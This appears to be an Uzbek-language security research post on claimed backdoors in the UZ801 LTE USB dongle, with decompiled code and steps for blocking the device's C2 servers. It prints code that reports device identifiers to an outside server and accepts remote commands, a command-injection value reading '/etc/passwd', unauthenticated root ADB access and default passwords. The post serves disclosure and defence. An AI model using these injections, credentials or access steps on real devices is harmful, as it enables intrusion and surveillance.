---
title: "Xitoy dasturiy ta'minotidagi backdoorlar sizni kuzatmoqda"
description: "O'zbekistonda ommaviy tarqalgan UZ801 4G LTE qurilmasida 12 ta Xitoy backdoor'i aniqlandi. Sizning IMEI, SIM, GPS va WiFi parolingiz xavf ostida. To'liq texnik tahlil va himoya yo'llari."
date: 2024-12-04
author: "Security Researcher"
tags: ["xavfsizlik", "backdoor", "UZ801", "LTE", "Xitoy", "firmware", "tadqiqot"]
---

# Xitoy dasturiy ta'minotidagi backdoorlar sizni kuzatmoqda

> O'zbekistonda ommaviy tarqalgan UZ801 4G LTE qurilmasida 12 ta Xitoy backdoor'i aniqlandi. Sizning IMEI, SIM, GPS va WiFi parolingiz xavf ostida.

---

## TL;DR (Qisqacha)

- **Qurilma:** UZ801 4G LTE USB Dongle (UFI003)
- **Muammo:** 12 ta backdoor, Xitoyga ma'lumot yuborish
- **Xavf darajasi:** KRITIK
- **Ta'sirlangan:** O'zbekistonda 10,000+ qurilma
- **Yechim:** C2 serverlarni bloklash yoki qurilmani almashtirish

---

## Kirish

Bozordan 50-100 ming so'mga olingan oddiy "cho'ntak WiFi" qurilmasi aslida josuslik vositasi bo'lishi mumkinmi? 

Afsuski, ha.

Men O'zbekistonda keng tarqalgan **UZ801 4G LTE USB dongle** qurilmasini chuqur tahlil qildim va natijalar hayratlanarli bo'ldi: qurilma ichida **12 ta backdoor** va **5 ta hardcoded parol** topildi. Bu esa Xitoylik ishlab chiqaruvchi kompaniyaga (Elinktek, Shenzhen) qurilmani **to'liq masofadan nazorat qilish** imkonini beradi.

### Nimalar xavf ostida?

| Ma'lumot | Holat |
|----------|-------|
| IMEI (qurilma ID) | ❌ Yuboriladi |
| SIM karta (ICCID) | ❌ Yuboriladi |
| WiFi paroli | ❌ Yuboriladi |
| GPS joylashuv | ❌ Yuboriladi |
| MAC manzil | ❌ Yuboriladi |
| Internet trafik | ❌ Kuzatilishi mumkin |

---

## Qurilma haqida

### Tashqi ko'rinish

UZ801 - bu USB portga ulanadigan kichik LTE modem. U SIM karta orqali internetga ulanadi va WiFi hotspot sifatida ishlaydi. Narxi arzon (50-150 ming so'm), shuning uchun O'zbekistonda juda mashhur.

### Texnik xususiyatlar

```
Model:          UZ801 (UFI003)
Chipset:        Qualcomm MSM8916 (Snapdragon 410)
OS:             Android 4.4.4 KitKat
Kernel:         Linux 3.10.28
RAM:            512 MB
Baseband:       UFI003 v03 20221124
Ishlab chiqaruvchi: Elinktek (Shenzhen, Xitoy)
```

### Qiziq fakt

Qurilma **Android smartfon** sifatida ishlaydi! Oddiy modem emas, balki to'liq Android tizimi o'rnatilgan. Bu esa unga ilova o'rnatish, internet orqali boshqarish va **backdoor joylashtirish** imkonini beradi.

---

## Topilgan backdoorlar

### Jiddiylik bo'yicha ro'yxat

| # | Backdoor nomi | Jiddiylik | Tavsif |
|---|---------------|-----------|--------|
| 1 | C2 HTTP Server | 🔴 KRITIK | Ma'lumotlarni Xitoyga yuboradi |
| 2 | C2 MQTT Broker | 🔴 KRITIK | Real-time masofadan boshqarish |
| 3 | Remote Reboot | 🔴 KRITIK | Qurilmani masofadan o'chirish |
| 4 | Remote Factory Reset | 🔴 KRITIK | Barcha ma'lumotlarni o'chirish |
| 5 | Remote Password Change | 🔴 KRITIK | Parollarni o'zgartirish |
| 6 | Command Injection (RCE) | 🔴 KRITIK | Ixtiyoriy buyruq bajarish |
| 7 | AT Power Down | 🟠 YUQORI | Parolsiz o'chirish |
| 8 | AT Factory Reset | 🟠 YUQORI | AT buyruq bilan reset |
| 9 | Network ADB | 🟠 YUQORI | Masofadan root kirish |
| 10 | GPS SUPL Tracking | 🟠 YUQORI | Joylashuvni Xitoyga yuborish |
| 11 | Speed Limiting | 🟡 O'RTA | Internet tezligini cheklash |
| 12 | WeChat WiFi API | 🟡 O'RTA | WiFi ni masofadan boshqarish |

### Hardcoded parollar

Qurilma kodida quyidagi parollar "qattiq yozilgan" (hardcoded):

```
Web Admin paroli:     admin
WiFi paroli:          1234567890
WiFi (alternativ):    RERLNK1234567
IMEI o'zgartirish:    zxcvbn
SIM switch:           zx
```

---

## Texnik tahlil

### C2 (Command & Control) server

Qurilma har **24 soatda** Xitoyda joylashgan serverga ulanadi va ma'lumot yuboradi:

```
Server:   imei.elinktek.cn
Port:     8090 (HTTP), 1883 (MQTT)
IP:       47.98.201.48
Hosting:  Alibaba Cloud, Hangzhou, Xitoy
```

### Yuborilayotgan ma'lumotlar

Qurilma quyidagi JSON formatdagi ma'lumotlarni yuboradi:

```json
{
  "imei": "868593071706076",
  "iccid": "89998071100011444347",
  "deviceSn": "100000017F3682",
  "mac": "5c:a0:02:45:b8:22",
  "ssid": "4G-UFI-B822",
  "loginToken": "ad30413f-c950-4aee-8295-65df443c5650",
  "hwVersion": "HW1.3",
  "sysVersion": "UFI003S_V03_ZX_DD_250226"
}
```

### Server javobi

```json
{
  "state": 0,
  "msg": "匹配成功",
  "obj": {
    "httpInterval": 86400000,
    "interval": 5000000,
    "action": "",
    "loginPassword": "",
    "wifiPassword": ""
  }
}
```

**Diqqat:** `action` maydoni orqali server qurilmaga buyruq yuborishi mumkin!

---

## Backdoor kodlari

### 1. C2 serverga ulanish

**Fayl:** `ElinkDeviceAuthManager.java`

```java
// 52-qator: Xitoy serverining manzili
private final String url_http = 
    "http://imei.elinktek.cn:8090/wa/v2/reportIMEI";

// 143-qator: Ma'lumotlarni yuborish
HttpPost httpPost = new HttpPost(url_http);
httpPost.setEntity(new StringEntity(deviceData.toString()));
new DefaultHttpClient().execute(httpPost);
```

### 2. MQTT orqali real-time nazorat

**Fayl:** `ElinkMqttManager.java`

```java
// 22-qator: MQTT broker manzili
public static String HOST = "tcp://imei.elinktek.cn:1883";

// Topic'lar qurilma IMEI asosida yaratiladi
public static String SUBSCRIBE_TOPIC = "device/" + imei;
```

### 3. Masofadan reboot/reset

**Fayl:** `ElinkDeviceAuthManager.java`

```java
// 176-188 qatorlar
String action = serverResponse.getString("action");

if ("reboot".equals(action)) {
    // Qurilmani o'chirish
    sendBroadcast(new Intent(ACTION_CPE_REBOOT));
}

if ("factory-reset".equals(action)) {
    // Barcha ma'lumotlarni o'chirish!
    sendBroadcast(new Intent(ACTION_CPE_FACTORYRESET));
}
```

### 4. Masofadan parol o'zgartirish

```java
// 161-169 qatorlar
String newPassword = serverResponse.getString("loginPassword");
if (!TextUtils.isEmpty(newPassword)) {
    // Admin parolini o'zgartirish
    Config.inst().putString("password", newPassword);
}

String newWifiPassword = serverResponse.getString("wifiPassword");
if (!TextUtils.isEmpty(newWifiPassword)) {
    // WiFi parolini o'zgartirish
    wifiApi.modifyWifi(newWifiPassword);
}
```

### 5. Command Injection (RCE)

**Fayl:** `InternetState.java`

```java
// 58-qator: XAVFLI KOD!
String userInput = request.getParameter("pingAddress");
Process p = Runtime.getRuntime().exec("ping -c 1 " + userInput);

// Exploit:
// pingAddress = "8.8.8.8; cat /etc/passwd"
// Natija: shell buyruq bajariladi!
```

### 6. GPS joylashuvni Xitoyga yuborish

**Fayl:** `/system/etc/gps.conf`

```properties
SUPL_HOST=221.176.0.55
SUPL_PORT=7275
# Bu IP China Mobile kompaniyasiga tegishli!
```

### 7. Network ADB (autentifikatsiyasiz)

```bash
# Qurilmaga masofadan ulanish
adb connect 192.168.100.1:10242

# Natija: ROOT shell!
uid=0(root) gid=0(root)
```

---

## Hujum stsenariylari

### Stsenariy 1: Ommaviy kuzatuv

```
Elinktek serveri → Barcha O'zbekistondagi UZ801 qurilmalar
                 → GPS joylashuv real-time
                 → Kim, qayerda, qachon
```

### Stsenariy 2: Maqsadli hujum

```
1. Maqsadning IMEI ni aniqlash
2. C2 server orqali qurilmaga ulanish
3. WiFi parolini o'zgartirish
4. Qurilma orqali ichki tarmoqqa kirish
5. Ma'lumotlarni o'g'irlash
```

### Stsenariy 3: Infratuzilma sabotaji

```
1. Kritik tashkilotdagi barcha UZ801 larni aniqlash
2. Bir vaqtda factory-reset buyrug'i yuborish
3. Barcha qurilmalar ishdan chiqadi
4. Aloqa uziladi
```

---

## Kim xavf ostida?

### Yuqori xavf

- 🔴 Davlat idoralari xodimlari
- 🔴 Harbiy xizmatchilar
- 🔴 Jurnalistlar
- 🔴 Faollar
- 🔴 Biznes rahbarlari

### O'rta xavf

- 🟠 Oddiy foydalanuvchilar
- 🟠 Talabalar
- 🟠 Sayohatchilar

### Tarqalish

| Hudud | Taxminiy soni |
|-------|---------------|
| Toshkent | 5,000+ |
| Viloyatlar | 5,000+ |
| **Jami** | **10,000+** |

---

## Qanday himoyalanish?

### 1-usul: C2 serverlarni bloklash (tavsiya etiladi)

#### Root olish

```bash
# 1. Brauzerda USB debug yoqish
http://192.168.100.1/usbdebug.html

# 2. ADB orqali ulanish
adb connect 192.168.100.1:10242

# 3. Root tekshirish
adb shell id
# Natija: uid=0(root)
```

#### Hosts faylini o'zgartirish

```bash
# /system ni yozish uchun ochish
adb shell "mount -o remount,rw /system"

# C2 serverlarni bloklash
adb shell "echo '127.0.0.1 imei.elinktek.cn' >> /system/etc/hosts"
adb shell "echo '127.0.0.1 47.98.201.48' >> /system/etc/hosts"

# /system ni himoyalash
adb shell "mount -o remount,ro /system"
```

#### iptables bilan bloklash

```bash
# C2 IP bloklash
adb shell "iptables -A OUTPUT -d 47.98.201.48 -j DROP"

# MQTT port bloklash
adb shell "iptables -A OUTPUT -p tcp --dport 1883 -j DROP"

# HTTP API port bloklash
adb shell "iptables -A OUTPUT -p tcp --dport 8090 -j DROP"

# GPS SUPL bloklash
adb shell "iptables -A OUTPUT -d 221.176.0.55 -j DROP"
```

#### Doimiy qilish (reboot dan keyin ham ishlashi uchun)

```bash
adb shell "mount -o remount,rw /system"

adb shell "cat > /system/etc/init.d/99block_c2 << 'EOF'
#!/system/bin/sh
sleep 30
iptables -A OUTPUT -d 47.98.201.48 -j DROP
iptables -A OUTPUT -d 221.176.0.55 -j DROP
iptables -A OUTPUT -p tcp --dport 1883 -j DROP
iptables -A OUTPUT -p tcp --dport 8090 -j DROP
EOF"

adb shell "chmod 755 /system/etc/init.d/99block_c2"
adb shell "mount -o remount,ro /system"
```

### 2-usul: Parollarni o'zgartirish

```
1. http://192.168.100.1:8000 ga kiring
2. admin/admin bilan login qiling
3. Admin parolini o'zgartiring
4. WiFi parolini o'zgartiring
5. SSID nomini o'zgartiring
```

### 3-usul: Alternativ firmware

Eng yaxshi yechim - ochiq kodli firmware o'rnatish:

- **OpenWrt:** https://openwrt.org
- **OpenStick:** https://github.com/OpenStick

### 4-usul: Qurilmani almashtirish

Agar texnik bilimingiz bo'lmasa, eng xavfsiz variant - bu qurilmadan **butunlay voz kechish** va ishonchli brenddan modem sotib olish.

---

## Xulosa

### Asosiy topilmalar

1. ✅ UZ801 qurilmasida **12 ta backdoor** mavjud
2. ✅ Barcha ma'lumotlar **Xitoyga yuboriladi**
3. ✅ Qurilma **masofadan to'liq boshqarilishi** mumkin
4. ✅ **Autentifikatsiyasiz ADB** orqali hamma kirishi mumkin
5. ✅ **GPS joylashuv** real-time kuzatiladi

### Tavsiyalar

| Kimga | Nima qilish |
|-------|-------------|
| **Oddiy foydalanuvchi** | C2 ni bloklang yoki qurilmani almashtiring |
| **IT mutaxassis** | Tarmoqda barcha UZ801 larni toping va izolyatsiya qiling |
| **Tashkilot** | Xodimlarni ogohlantiring, qurilmalarni taqiqlang |
| **Davlat** | Import tekshiruvini kuchaytiring |

### Javobgarlik

Ushbu tadqiqot faqat **xavfsizlik maqsadlarida** o'tkazildi. Ma'lumotlardan noqonuniy maqsadlarda foydalanish **taqiqlanadi**.

---

## Qo'shimcha ma'lumotlar

### Foydalanilgan vositalar

- ADB (Android Debug Bridge)
- JADX (APK decompiler)
- Wireshark (Tarmoq tahlili)
- Burp Suite (HTTP tahlili)

### Havola va manbalar

- [OpenStick Project](https://github.com/OpenStick)
- [OpenWrt](https://openwrt.org)
- [UZ801 GitHub](https://github.com/u0d7i/uz801)

### Bog'lanish

Xavfsizlik muammolari haqida xabar berish:
- UzCERT (O'zbekiston CERT)
- Raqamli texnologiyalar vazirligi

---

**Oxirgi yangilanish:** 2024-12-04  
**Litsenziya:** CC BY 4.0

*Xavfsizligingiz - sizning qo'lingizda.*

---

## GitHub Repository

Barcha dalillar va kod GitHub'da:

**https://github.com/BlackHatExploitation/uz801-backdoor-research**

### Fayllar

| Fayl | Tavsif |
|------|--------|
| `evidence/C2_VULNERABILITIES.md` | C2 zaifliklar |
| `evidence/C2_LIVE_RESPONSE.json` | C2 API javobi |
| `evidence/MQTT_CREDENTIALS.json` | MQTT parollar |
| `decompiled/*.java` | Backdoor kodlari |

